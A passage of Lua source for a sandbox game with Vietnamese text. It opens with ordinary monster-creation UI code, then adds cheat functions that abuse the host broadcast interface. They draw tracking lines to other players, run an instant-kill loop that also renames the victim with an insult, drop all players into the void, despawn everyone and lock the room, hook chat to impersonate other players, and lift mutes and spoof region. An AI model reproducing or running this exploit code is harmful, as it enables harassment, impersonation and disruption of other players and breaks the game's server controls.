				local id = attributes[i].CurVal
				local btn = getglobal("SingleCreate" .. attributes[i].Type .. widgetIndex[attributes[i].Type] .. "Btn")
				local icon = getglobal(btn:GetName() .. "Icon")
				name:SetText(GetS(attributes[i].Name_StringID))
				if attributes[i].CurVal ~= main.constants.INIT_ID then
					btn:Show()
					curChooseMonsterDef = ModEditorMgr:getMonsterDefById(id)
					if not curChooseMonsterDef then
						curChooseMonsterDef = MonsterCsv:get(id)
					end
					if curChooseMonsterDef then
						setIcon(icon, curChooseMonsterDef)
						choose:SetText(curChooseMonsterDef.Name)
						choose:Show()
						attrBtn:Show()
						icon:Show()
					end
				else
					choose:Hide()
					attrBtn:Hide()
					icon:Hide()
				end
			end
			frame:SetClientID(i)
			if i == 1 then
				frame:SetPoint("bottom", "SingleCreateAttrBox", "top", 0, pointY)
			else
				frame:SetPoint("top", "SingleCreateAttrBoxPlane", "top", 0, pointY)
			end
			if attributes[i].HelpButton then
				getglobal("SingleCreate" .. attributes[i].Type .. widgetIndex[attributes[i].Type] .. "HelpBtn"):Show()
			end
			if 1 < i and attributes[i].CanShow then
				pointY = pointY + height[attributes[i].Type]
			end
			if attributes[i].CanShow then
				frame:Show()
			else
				frame:Hide()
			end
		else
			Log("ERROR : uiFrame is nil")
		end
		widgetIndex[attributes[i].Type] = widgetIndex[attributes[i].Type] + 1
	end
	if pointY < 516 then
		pointY = 516
	end
	getglobal("SingleCreateAttrBoxPlane"):SetHeight(pointY)
end

local function getTableByType(type)
	local defs = main.organismdefs
	for i = 1, #defs do
		if type == defs[i].Type then
			return defs[i].t
		end
	end
	return nil
end

function UpdateOrganismGridBox()
	if checkedHaloName then
		getglobal(checkedHaloName .. "Checked"):Hide()
	end
	getglobal("OrganismGridBox"):resetOffsetPos()
	local typeTable = getTableByType(curChooseType)
	if typeTable == nil then
		ShowGameTips(GetS(3758), 3)
		getglobal("ChooseOrganismFrame"):Hide()
		return
	end
	local num = #typeTable
	for i = 1, main.constants.MAX_ORGANISM_GRID_NUM do
		local grid = getglobal("OrganismGrid" .. i)
		if i <= num then
			grid:Show()
			grid:SetClientID(typeTable[i].ID)
			local icon = getglobal(grid:GetName() .. "Icon")
			setIcon(icon, typeTable[i])
		else
			grid:Hide()
		end
	end
	local height = 333 + math.ceil((num - 36) / 9) * 84
	if height < 333 then
		height = 333
	end
	getglobal("OrganismGridBoxPlane"):SetSize(755, height)
end

function SetChooseOrganismFrame()
	LoadOrganismDef()
	SetChooseOrganismFrameTab()
	UpdateOrganismGridBox()
	getglobal("ChooseOrganismFrame"):Show()
end

function SetChooseOrganismFrameTab()
	local defs = main.organismdefs
	for i = 1, main.constants.MAX_TAB_NUM do
		local tab = getglobal("ChooseOrganismFrameTabs" .. i)
		if tab then
			local name = getglobal("ChooseOrganismFrameTabs" .. i .. "Name")
			local normal = getglobal("ChooseOrganismFrameTabs" .. i .. "Normal")
			local checked = getglobal("ChooseOrganismFrameTabs" .. i .. "Checked")
			tab:SetClientID(i)
			if defs[i] then
				if defs[i].Type == curChooseType then
					normal:Hide()
					checked:Show()
				else
					normal:Show()
					checked:Hide()
				end
				tab:Show()
				local type = defs[i].Type
				local nameStr = main.constants.TAB_NAME_STRING_ID[type]
				name:SetText(nameStr or "Phân loại" .. type)
			else
				tab:Hide()
			end
		end
	end
end

function LoadOrganismDef()
	main.organismdefs = {}
	local defs = main.organismdefs
	for i = 1, #main.config.defaultMonsters do
		local one = main.config.defaultMonsters[i]
		for j = 1, #one.ID do
			local def = MonsterCsv:get(one.ID[j])
			if def then
				local t = getTableByType(one.Type)
				if t == nil then
					table.insert(defs, {Type = one.Type, t = {def}})
				else
					table.insert(t, def)
				end
			end
		end
	end
	table.sort(defs, function(a, b)
		return a.Type < b.Type
	end)
end

function CreateMonsterHelpBtn_OnClick()
	hideHelpBtn(3)
	local btn = main.config.helpButtons.SingleCreateSelection1HelpBtn
	local attr
	if next(btn.children) == nil then
		for i = 1, #btn.childName do
			btn.children[btn.childName[i]] = getglobal(btn.name .. btn.childName[i])
		end
	end
	setIcon(btn.children.Icon, curChooseMonsterDef)
	btn.children.Choose:SetText(curChooseMonsterDef.Name)
	local typeId = getType(curChooseMonsterDef.ID)
	local typeName = main.constants.TAB_NAME_STRING_ID[typeId] or "Phân loại không xác định"
	btn.children.Attribute:SetText(GetS(1107) .. GetS(8503) .. typeName)
	btn.children.Life:SetText(GetS(4300) .. GetS(8503) .. curChooseMonsterDef.Life)
	local atkpoint = 0
	if 0 <= curChooseMonsterDef.AttackType and curChooseMonsterDef.AttackType <= 2 then
		atkpoint = curChooseMonsterDef.Attacks[curChooseMonsterDef.AttackType]
	end
	btn.children.Attack:SetText(GetS(4302) .. GetS(8503) .. atkpoint)
	if tostring(curChooseMonsterDef.Desc) ~= "" then
		btn.children.Details:SetText(curChooseMonsterDef.Desc)
	else
		btn.children.Details:SetText(GetS(58))
	end
	if btn.children.Bkg and btn.children.Bkg:IsShown() then
		attr = btn.childrenAttr.closed
	else
		attr = btn.childrenAttr.opening
	end
	for i = 1, #attr do
		local fun = attr[i]
		local obj = getglobal(btn.name .. fun[2])
		if fun[1] == "point" then
			obj:SetPoint(fun[3], fun[4], fun[5], fun[6], fun[7])
		elseif fun[1] == "size" then
			obj:SetSize(fun[3], fun[4])
		elseif fun[1] == "strata" then
			obj:SetFrameStrataInt(fun[3])
		end
	end
	for i = 1, #btn.childName do
		local child = btn.children[btn.childName[i]]
		if child:IsShown() then
			child:Hide()
		else
			child:Show()
		end
	end
end

function SingleCreateFeatureHelpBtn_OnClick()
	local bkg, tips
	if string.find(this:GetName(), "Slider") then
		hideHelpBtn(1)
		bkg = getglobal("SingleCreateSlider2HelpBtnBkg")
		tips = getglobal("SingleCreateSlider2HelpBtnTips")
		if bkg:IsShown() then
			getglobal("SingleCreateSlider2HelpBtnNormal"):SetPoint("topleft", "SingleCreateSlider2HelpBtn", "topleft", 0, 0)
		else
			getglobal("SingleCreateSlider2HelpBtnNormal"):SetPoint("bottomright", "SingleCreateSlider2HelpBtn", "bottomright", 0, 0)
			this:SetSize(240, 200)
		end
	else
		hideHelpBtn(2)
		bkg = getglobal("SingleCreateSwitch1HelpBtnBkg")
		tips = getglobal("SingleCreateSwitch1HelpBtnTips")
		if bkg:IsShown() then
		else
			this:SetSize(220, 220)
		end
	end
	if bkg:IsShown() then
		bkg:Hide()
		tips:Hide()
		this:SetFrameStrataInt(4)
		this:SetSize(30, 31)
	else
		this:SetFrameStrataInt(5)
		bkg:Show()
		tips:Show()
	end
end

function CreateSliderTemplateLeftBtn_OnClick()
	hideHelpBtn()
	local value = getglobal(this:GetParent() .. "Bar"):GetValue()
	local index = this:GetParentFrame():GetClientID()
	local widget = main.config.widgetAttributes[index]
	value = value - widget.Step
	getglobal(this:GetParent() .. "Bar"):SetValue(value)
end

function CreateSliderTemplateBar_OnValueChanged()
	hideHelpBtn()
	local value = this:GetValue()
	local ratio = (value - this:GetMinValue()) / (this:GetMaxValue() - this:GetMinValue())
	if 1 < ratio then ratio = 1 end
	if ratio < 0 then ratio = 0 end
	local width = math.floor(183 * ratio)
	getglobal(this:GetName() .. "Pro"):ChangeTexUVWidth(width)
	getglobal(this:GetName() .. "Pro"):SetWidth(width)
	local index = this:GetParentFrame():GetClientID()
	local t = main.config.widgetAttributes[index]
	t.CurVal = value
	local valFont = getglobal(this:GetParent() .. "Val")
	if t.ValShowType then
		if t.ValShowType == "Int" then
			valFont:SetText(value)
		elseif t.ValShowType == "IntUnit" then
			valFont:SetText(value .. GetS(t.Unit_StringID))
		end
	end
end

function CreateSliderTemplateRightBtn_OnClick()
	hideHelpBtn()
	local value = getglobal(this:GetParent() .. "Bar"):GetValue()
	local index = this:GetParentFrame():GetClientID()
	local widget = main.config.widgetAttributes[index]
	value = value + widget.Step
	getglobal(this:GetParent() .. "Bar"):SetValue(value)
end

function CreateSelBtnTemplate_OnClick()
	if getglobal("SingleCreateSelection1HelpBtnBkg"):IsShown() then
		CreateMonsterHelpBtn_OnClick()
	end
	hideHelpBtn()
	SetChooseOrganismFrame()
end

function CreateSwitchTemplateBtn_OnClick(swithcName, state)
	hideHelpBtn()
	local switch = getglobal(swithcName)
	local index = switch:GetParentFrame():GetClientID()
	local widget = main.config.widgetAttributes[index]
	state = state == 1
	widget.CurVal = state
	if state then
		main.config.widgetAttributes[index + 1].CanShow = true
	else
		main.config.widgetAttributes[index + 1].CanShow = false
	end
	UpdateCreateMonsterFrame()
end

function hzwj()
if not IsInMap() or not CurMainPlayer then
    ShowGameTipsWithoutFilter("#cFF7aadHãy vào phòng trước")
    return
end
local myUin = AccountManager:getUin()
local size = ClientCurGame:requireArrayOfPlayers(-1, -1)
for i = 1, size do
    local targetPlayer = ClientCurGame:getIthPlayerInArray(i - 1)
    if targetPlayer then
        local targetUin = targetPlayer:getUin()
        if targetUin ~= myUin then
            local size = 100
            local color = 0xff0000
            local id = 10230 + i 

            local x, y, z = CurMainPlayer:getPosition(0, 0, 0)
            local new_x = x / 100
            local new_y = y / 100 + 90
            local new_z = z / 100

            GraphicsManager:createGraphicsLine(3, 0, targetUin, 0, 0, 0, size, color, id, new_x, new_y, new_z)
        end
    end
end
end

function sdsj()
    ShowTextInputSafe(function(text)
        local value = tonumber(text)
        if not value then
            ShowGameTipsWithoutFilter("Hãy nhập số hợp lệ (giá trị thời gian)")
            return
        end
        local tdata = {
            [1] = "gamerule",
            [2] = "setTimLocked",
            [3] = { value }
        }
        ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
    end)
end
function djdz()
    for a = 0, 100000 do
        threadpool:wait(3.0)
        CurMainPlayer:playAct(100210)
    end
end
function czbbd()
    if not IsInMap() or not CurMainPlayer then
        ShowGameTipsWithoutFilter("#cFF7aadHãy vào phòng trước")
        return
    end
    local x, y, z = CurMainPlayer:getPosition(0, 0, 0)
    local new_x, new_y, new_z = x / 100, y / 100, z / 100
    local tdata = {
        [1] = "world",
        [2] = "spawnMob",
        [3] = { new_x, new_y, new_z, 3109, 5, true }
    }
    ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
end

function fzbk()
    local BeInvitePanelCtrl, BeInvitePanelModel, BeInvitePanelView = GetInst("MiniUIManager"):GetMVC("BeInvitePanelAutoGen")
    local function BlockInviteEvent()
        ShowGameTipsWithoutFilter("#RThông báo: đã chặn gây treo")
    end
    
    function ShowActorInvite(isInvite) BlockInviteEvent() end
    
    function BeInvitePanelView:InitMessage(content)
        self.title_label:setText("")
        GetInst("MiniUIManager"):CloseUI("BeInvitePanelAutoGen")
        BlockInviteEvent()
    end
end

function ycbr()
    function startMapTeleport(AAA) end
end

function xgcm()
ShowTextInputSafe(function(text)
        AccountManager:requestModifyRole(text, 2, 0,false);
    end)
end

function zdtx()
PlayerCenterFrameHeadChange_OnClick(1);
end

function qcwp()
if not IsInMap() or not CurMainPlayer then
    ShowGameTipsWithoutFilter("#cFF7aadHãy vào phòng trước")
    return
end
local x, y, z = CurMainPlayer:getPosition(0, 0, 0)
local new_x, new_y, new_z = x / 100, y / 100, z / 100

local range = 1000
local tdata = {
    [1] = "world",
    [2] = "despawnItemByBox",
    [3] = {
        new_x - range, new_y - range, new_z - range,
        new_x + range, new_y + range, new_z + range 
    }
}
ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
end


function zxyj()
    local btn = getglobal("AccRideChangeBtn")
    if btn then
        btn:Show()
        btn:SetPoint("right", "AccRideCallBtn", "left", -75, 0)
        ShowGameTipsWithoutFilter("#c00ff00[DEAD] Đã mở nút đổi thú cưỡi")
    else
        ShowGameTipsWithoutFilter("#cff5555[DEAD] Không tìm thấy nút thú cưỡi")
    end
end

function pmwz()
ShowTextInputSafe(function(text)
        tdata = {}
    tdata[1] = "minitimer2";
    tdata[2] = "createTimer";
    tdata[3] = {""}
ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)

tdata = {}
    tdata[1] = "minitimer2";
    tdata[2] = "showTimerTips";
    tdata[3] = {{0},1,text,true}
ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
    end)
end

function kqqx()
local nameList = { 1, 2, 4, 8, 16,32, 256,512,2048}
        for _, enchantId in ipairs(nameList) do

tdata = {}
    tdata[1] = "player";
    tdata[2] = "setActionAttrState";
    tdata[3] = {AccountManager:getUin(),enchantId,true}
ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
end
end

function wsjy()
PermitsCallModuleScript("setSpamPreventionMinutes",0)
PermitsCallModuleScript("setPlayerGamePermits", 0, AccountManager:getUin(), CS_PERMIT_MUTE, false)
PermitsCallModuleScript("setPlayerMute", AccountManager:getUin())
end


function qhrb()
local country = "JP"
gFunc_setCountry(country)
gFunc_setCountryIP(country)
ShowGameTipsWithoutFilter("Đã chuyển sang khu vực Nhật Bản, mọi người hãy cùng chiến đấu đến khi khu vực Nhật không còn ai")
end

function jjsc()
BanItem(CurMainPlayer:getCurToolID());
	getglobal("MItemTipsFrame"):Hide()
	end
	
	
	
	function mczbj()
	function MapEdit_OnUse(player, world, x, y, z, dir)
local isStartMapEdit = MapEditManager:GetIsStartEdit()
			if not isStartMapEdit then 
				local param = {disableOperateUI = true}
				if not GetInst("MiniUIManager"):IsShown("MapEditAutoGen") then
					GetInst("MiniUIManager"):OpenUI("MapEditMainFrame", "miniui/miniworld/ugc_mapEdit", "MapEditAutoGen", param)
				end
				standReportEvent("2001", "MINI_MINEMAP_GAME_1", "", "develop_terraineditor")
			else
				MapEditManager:ExcuteCmdWithRBClicked()
				if GetInst("MiniUIManager"):GetCtrl("MapEdit") then
					GetInst("MiniUIManager"):GetCtrl("MapEdit"):MapEditUseStatistics()
				end
			end
end
end

function jqsw()
if not IsInMap() or not CurMainPlayer then
    ShowGameTipsWithoutFilter("#cFF7aadHãy vào phòng trước")
    return
end
local pickedActor = CurMainPlayer:GetPickActor()
local commonNameList = {
    "ice_qicaihua_01", "bossblock_room","aotu_06_leishenzhichui","jiguang01"
}

if pickedActor then
    local objid = pickedActor:getObjId()
    local objType = pickedActor:getObjType()
tdata = {}
    tdata[1] = "mob";
    tdata[2] = "setAtt";
    tdata[3] = {objid,5200000001314,1}
ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
tdata = {}
    tdata[1] = "mob";
    tdata[2] = "setAtt";
    tdata[3] = {objid,5200000001314,2}
ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
tdata = {}
    tdata[1] = "mob";
    tdata[2] = "setAtt";
    tdata[3] = {objid,520000001314,17}
ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
tdata = {}
    tdata[1] = "mob";
    tdata[2] = "setAtt";
    tdata[3] = {objid,5200000001314,18}
ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
tdata = {}
    tdata[1] = "mob";
    tdata[2] = "setAtt";
    tdata[3] = {objid,5,21}
ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
    for i = 1, #commonNameList do
    local tdata = {
        [1] = "actor",
        [2] = "playBodyEffectByFile",
        [3] = {objid,commonNameList[i], true}
    }
    ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
    tdata = {}
    tdata[1] = "actor";
    tdata[2] = "changeCustomModel";
    tdata[3] = {objid,[=[skin_38]=]}
ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
tdata = {}
    tdata[1] = "actor";
    tdata[2] = "setnickname";
    tdata[3] = {objid,"#b#RThiên binh thiên tướng"}
ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
    
    end
    end
    end
    

function wjzxms()

GetInst("MiniUIManager"):CloseUI("main_songbookAutoGen")

GetInst("MessageBoxInterface"):dualBtnBox(
    "Bên trái dừng hạ gục tức thì\nBên phải bật và chọn mục tiêu", 
    "Đóng",  
    nil, 
    function(userData, btnType)
        if btnType == 0 then 

            _G.wjzxms_enabled = false
            ShowGameTipsWithoutFilter("#cFF0000Đã dừng hạ gục tức thì")
        elseif btnType == 1 then 
            _G.wjzxms_enabled = true

            if not ClientCurGame or not ClientCurGame:isInGame() then
                ShowGameTipsWithoutFilter("#cFF0000Hãy vào phòng game trước")
                _G.wjzxms_enabled = false
                return
            end

            LoadHomelandLuas()

            local uin_list = GetPlayerUinList()
            
            if #uin_list == 0 then
                ShowGameTipsWithoutFilter("#cFF0000Phòng hiện tại không có người chơi khác")
                _G.wjzxms_enabled = false
                return
            end

            local data = {
                visit = {
                    history_num = "Chọn mục tiêu hạ gục tức thì",
                    today_num = "#cFF7aad" .. #uin_list
                },
                event_home = {{param1 = 0, event_id = 5, event_time = 0}},
                event_visit = {}
            }
            
            for i = 1, #uin_list do
                data.event_visit[i] = {uin = uin_list[i], event_id = 5, event_time = 0}
            end

            GetInst("UIManager"):Open("HomeEventRecord")
            GetInst("UIManager"):GetCtrl("HomeEventRecord"):UpdateUI(data)
            getglobal("HomeEventRecordTitleFrameName"):SetText("Hãy chọn người chơi cần hạ gục tức thì")
            getglobal("HomeEventRecordTodayVisterText"):SetText("#cFF7aadDanh sách người chơi")
            getglobal("HomeEventRecordTotalVisterText"):SetText("#cFF7aadNhấn để bắt đầu hạ gục tức thì")

            local ctrl = GetInst("UIManager"):GetCtrl("HomeEventRecord")

            local originalFunc = ctrl.EnterFriendHomeBtn_OnClick
            
            function ctrl:EnterFriendHomeBtn_OnClick()

                GetInst("UIManager"):Close("HomeEventRecord")

                ctrl.EnterFriendHomeBtn_OnClick = originalFunc

                local targetUin = this:GetClientID()

                if whitelist[targetUin] then
                    ShowGameTipsWithoutFilter("#RCấm sử dụng chức năng này với VIP", 3)
                    _G.wjzxms_enabled = false 
                    return
                end
                ShowGameTipsWithoutFilter("#c00ffffĐã chọn người chơi:" .. targetUin .. ", bắt đầu vòng lặp hạ gục tức thì")

                threadpool:work(function()
                local pickedActor = CurMainPlayer and CurMainPlayer:GetPickActor() or nil
                        if not pickedActor then
                            _G.wjzxms_enabled = false
                            ShowGameTipsWithoutFilter("#cFF0000Không có đối tượng nào tại tâm ngắm")
                            return
                        end
                        if pickedActor then
                            local objid = pickedActor:getObjId()
                            local objType = pickedActor:getObjType()
                    local myUin = AccountManager:getUin()
                    local loopCount = 0
                    
                    while _G.wjzxms_enabled do
                        loopCount = loopCount + 1

                        if loopCount % 10 == 1 then
                            local keepDisable = {
                                [1] = "player",
                                [2] = "setActionAttrState",
                                [3] = {objid, 32, false}
                            }
                            pcall(function()
                                ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, keepDisable)
                            end)
                        end

                        local forceBoxUI = {
                            [1] = "player",
                            [2] = "forceOpenBoxUI",
                            [3] = {objid, 797}
                        }
                        pcall(function()
                            ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, forceBoxUI)
                        end)

                        local changeName = {
                            [1] = "actor",
                            [2] = "setnickname",
                            [3] = {objid, '#RChó'}
                        }
                        pcall(function()
                            ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, changeName)
                        end)

                        local changeModel = {
                            [1] = "actor",
                            [2] = "changeCustomModel",
                            [3] = {objid, "mob_3407"}
                        }
                        pcall(function()
                            ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, changeModel)
                        end)

                        local disableAttack = {
                            [1] = "player",
                            [2] = "setActionAttrState",
                            [3] = {objid, 32, false}
                        }
                        pcall(function()
                            ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, disableAttack)
                        end)

                        local setAttackable = {
                            [1] = "player",
                            [2] = "setActionAttrState",
                            [3] = {objid, 64, true}
                        }
                        pcall(function()
                            ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, setAttackable)
                        end)

                        local clearBuff = {
                            [1] = "buff",
                            [2] = "clearAllBuff",
                            [3] = {objid}
                        }
                        pcall(function()
                            ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, clearBuff)
                        end)

                        local effect1 = {
                            [1] = "actor",
                            [2] = "playBodyEffectByFile",
                            [3] = {objid, "jiguang01", true}
                        }
                        pcall(function() 
                            ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, effect1) 
                        end)

                        local effect2 = {
                            [1] = "actor",
                            [2] = "playBodyEffectByFile",
                            [3] = {objid, "aotu_06_leishenzhichui", true}
                        }
                        pcall(function() 
                            ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, effect2) 
                        end)

                        local setAttr1 = {
                            [1] = "player",
                            [2] = "setAtt",
                            [3] = {objid, 1, 1}
                        }
                        pcall(function() 
                            ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, setAttr1) 
                        end)
                        
                        local setAttr2 = {
                            [1] = "player",
                            [2] = "setAtt",
                            [3] = {objid, 1, 2}
                        }
                        pcall(function() 
                            ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, setAttr2) 
                        end)
                            local hurt = {
                                [1] = "actor",
                                [2] = "playerHurt",
                                [3] = {targetUin, objid, 1.8e+308, 0}
                            }
                            pcall(function() 
                                ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, hurt) 
                            end)

                        if loopCount % 10 == 0 then
                            ShowGameTipsWithoutFilter("#c00ffffĐã tấn công " .. loopCount .. " lần")
                        end
                        
                        threadpool:wait(0.0001)
                    end

                    local enableAttack = {
                        [1] = "player",
                        [2] = "setActionAttrState",
                        [3] = {objid, 32, true}
                    }
                    pcall(function()
                        ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, enableAttack)
                        ShowGameTipsWithoutFilter("#c00ff00Đã khôi phục khả năng tấn công của mục tiêu")
                    end)

                    ShowGameTipsWithoutFilter("#cFF0000Vòng lặp hạ gục tức thì kết thúc, tổng số lần tấn công " .. loopCount .. " lần")
                end
                end)
            end
        end
    end
)
end


function zxph()
InitGameAPI()
GameVmTriggerInit()
local playerUin = AccountManager:getUin()

local ret, posx, posy, posz = GameVM.Player:getAimPos(playerUin)

if ret == ErrorCode.OK then
    local centerX = math.floor(posx)
    local centerY = math.floor(posy)
    local centerZ = math.floor(posz)
    ShowGameTipsWithoutFilter("#c00ff00Tâm ngắm chỉ tới: " .. centerX .. ", " .. centerY .. ", " .. centerZ)
    ShowGameTipsWithoutFilter("#cFFAA00Phá khu vực 3x3")
    for dx = -1, 1 do
        for dy = -1, 1 do
            for dz = -1, 1 do
                local blockX = centerX + dx
                local blockY = centerY + dy
                local blockZ = centerZ + dz
                
                local tdata = {
                    [1] = "block",
                    [2] = "destroyBlock",
                    [3] = { blockX, blockY, blockZ, false }
                }
                ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
                
                threadpool:wait(0.01)  
            end
        end
    end
else
    ShowGameTipsWithoutFilter("#cFF0000Không thể lấy vị trí tâm ngắm")
end
end
function qtxk()
if ClientCurGame:isInGame() and CurWorld and CurWorld:getOWID() and AccountManager:getMultiPlayer() > 0 then
            local num = ClientCurGame:getNumPlayerBriefInfo()
            for i = 1, num do
                local briefInfo = ClientCurGame:getPlayerBriefInfo(i-1)
                if briefInfo and briefInfo.uin and briefInfo.uin > 1000 then
                    local x, y, z = CurMainPlayer:getPosition(0, 0, 0)
                    local new_x = x / 100
                    local new_y = y / 100
                    local new_z = z / 100
                    tdata = {}
                    tdata[1] = "player";
                    tdata[2] = "setPosition";
                    tdata[3] = {briefInfo.uin,new_x,-99,new_z}
                    ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)   
                end
            end
        end
        end


function yfgb()
if not IsInMap() then
    ShowGameTipsWithoutFilter("#cFF7aadHãy vào phòng trước")
    return
end
tdata = {}
    tdata[1] = "minitimer2";
    tdata[2] = "createTimer";
    tdata[3] = {""}
ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)

tdata = {}
    tdata[1] = "minitimer2";
    tdata[2] = "startBackwardTimer";
    tdata[3] = {1,5,false}
ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)

tdata = {}
    tdata[1] = "minitimer2";
    tdata[2] = "showTimerTips";
    tdata[3] = {{0},1,[=[#RPhòng sắp đóng:#B]=],true}
ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
ShowGameTipsWithoutFilter("OK")


threadpool:wait(5.0) 
 local myUin = AccountManager:getUin()
    local playerCount = ClientCurGame:requireArrayOfAllPlayers()
    for i = 1, playerCount do
        local targetPlayer = ClientCurGame:getIthPlayerInArray(i - 1)
        if targetPlayer then
            local targetUin = targetPlayer:getUin()
            if targetUin ~= myUin then
        local removeData = {
            [1] = "world",
            [2] = "despawnActor",
            [3] = { targetUin }
        }
        ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, removeData)
    end
    end
    end
    tdata = {}
    tdata[1] = "gamerule";
    tdata[2] = "setAllowMidwayJoin";
    tdata[3] = {0}
    ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
    end
local nicknameCache = {}

function getNickname(uin)
    if nicknameCache[uin] then return nicknameCache[uin] end
    
    local nickname = nil
    if ClientCurGame and ClientCurGame:isInGame() and CurWorld and CurWorld:getOWID() then
        local num = ClientCurGame:getNumPlayerBriefInfo() or 0
        for i = 1, num do
            local briefInfo = ClientCurGame:getPlayerBriefInfo(i - 1)
            if briefInfo and briefInfo.uin == uin and briefInfo.uin > 1000 and briefInfo.nickname then
                nickname = briefInfo.nickname
                break
            end
        end
    end
    
    if not nickname and GameVM and GameVM.Player then
        local _, wjmc11 = GameVM.Player:getNickname(uin)
        nickname = wjmc11 or nil
    end
    
    if nickname then nicknameCache[uin] = nickname end
    return nickname
end

function ClearNicknameCache()
    nicknameCache = {}
    ShowGameTipsWithoutFilter("Đã xóa bộ nhớ đệm biệt danh, sẽ lấy lại biệt danh người chơi")
end

function MffyByPlayerUin(Uin, Text)
    if not Uin or tonumber(Uin) <= 1000 then
        ShowGameTipsWithoutFilter("#cff0000UIN mô phỏng không hợp lệ, hãy chọn lại!")
        _G.customImitateUin = nil
        return
    end
    
    Text = tostring(Text or "")
    if Text == "" then
        ShowGameTipsWithoutFilter("#cff0000Nội dung phát biểu không được để trống!")
        return
    end
    
    local playerName = getNickname(Uin)
    if not playerName then
        ShowGameTipsWithoutFilter("#cff0000Người chơi đã chọn không tồn tại, không thể phát sóng!")
        _G.customImitateUin = nil
        return
    end
    
    trigger()
    
    if not ScriptSupportTask or not ScriptSupportTask.reportTaskToHost or not SSTASKID then
        ShowGameTipsWithoutFilter("#cff0000Thiếu giao diện phát sóng, không thể gửi tin nhắn!")
        return
    end
    
    local tdata = {
        [1] = "chat",
        [2] = "sendChat",
        [3] = { "#L" .. playerName .. "#n：#n#cffffff" .. Text, 1, 0 }
    }
    pcall(function() ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata) end)
end

function SetImitateUin(newUin)
    local validUin = tonumber(newUin) or 0
    local selfUin = AccountManager and AccountManager.getUin and AccountManager:getUin() or 0
    
    if validUin <= 1000 then
        ShowGameTipsWithoutFilter("#cff0000UIN người chơi không hợp lệ! Phải lớn hơn 1000")
        return
    end
    
    if whitelist[validUin] then
        ShowGameTipsWithoutFilter("#RCấm mô phỏng phát ngôn của người chơi VIP", 3)
        return
    end
    
    local playerName = getNickname(validUin)
    if not playerName then
        ShowGameTipsWithoutFilter("#cff0000Người chơi không tồn tại!")
        return
    end
    
    trigger()
    
    if ClientCurGame and ClientCurGame.sendChat and not _G._IsSendChatHooked then
        ClientCurGame.sendChat = function(self, ...)
            local args = {...}
            local Text = tostring(args[1] or "")
            MffyByPlayerUin(_G.customImitateUin, Text)
        end
        _G._IsSendChatHooked = true
    end
    
    _G.customImitateUin = validUin
    if validUin == selfUin then
        ShowGameTipsWithoutFilter("Đã khôi phục phát ngôn của bản thân")
    else
        ShowGameTipsWithoutFilter(playerName .. "#c00ffff Đã chuyển sang mô phỏng phát ngôn của người chơi này (có hiệu lực ngay)")
    end
end
function fzbr()
    _G.customImitateUin = nil
    _G._IsSendChatHooked = false
    
    if ClientCurGame and ClientCurGame.sendChat and not _G._IsSendChatHooked then
        ClientCurGame.sendChat = function(self, ...)
            local args = {...}
            local Text = tostring(args[1] or "")
            MffyByPlayerUin(_G.customImitateUin, Text)
        end
        _G._IsSendChatHooked = true
        ShowGameTipsWithoutFilter("Chặn trò chuyện đã có hiệu lực, hãy chọn người chơi cần mô phỏng từ danh sách thành viên phòng")
    else
        ShowGameTipsWithoutFilter("#cff0000Khởi tạo chặn trò chuyện thất bại! Không tìm thấy giao diện sendChat")
    end
    
    ShowPlayerList(function(uin) SetImitateUin(uin) end, "Mô phỏng phát ngôn")
end

function gbmf()
    _G.customImitateUin = AccountManager:getUin()
    SetImitateUin(AccountManager:getUin())
    ShowGameTipsWithoutFilter("Đã khôi phục phát ngôn của bản thân")
end

function ShowTextInputSafe(callback, title)

    local oldModify = NickModifyFrameModifyBtn_OnClick
    local oldModifyAbroad = NickModifyFrameModifyBtn_OnClickCallbackAbroad
    local oldCancel = CancelNickBtn_OnClick

    getglobal("NickModifyFrame"):Show()

    local titleCtrl = getglobal("NickModifyFrameTitle")
    if titleCtrl and titleCtrl.setText then
        titleCtrl:setText(title or "Nhập văn bản")
    end

    local editBox = getglobal("NickModifyFrameContentNameEdit")
    if editBox and editBox.setMaxChar then

        editBox:setMaxChar(999999)
    end

    local function restoreOriginalFunc()
        NickModifyFrameModifyBtn_OnClick = oldModify
        NickModifyFrameModifyBtn_OnClickCallbackAbroad = oldModifyAbroad
        CancelNickBtn_OnClick = oldCancel

    end

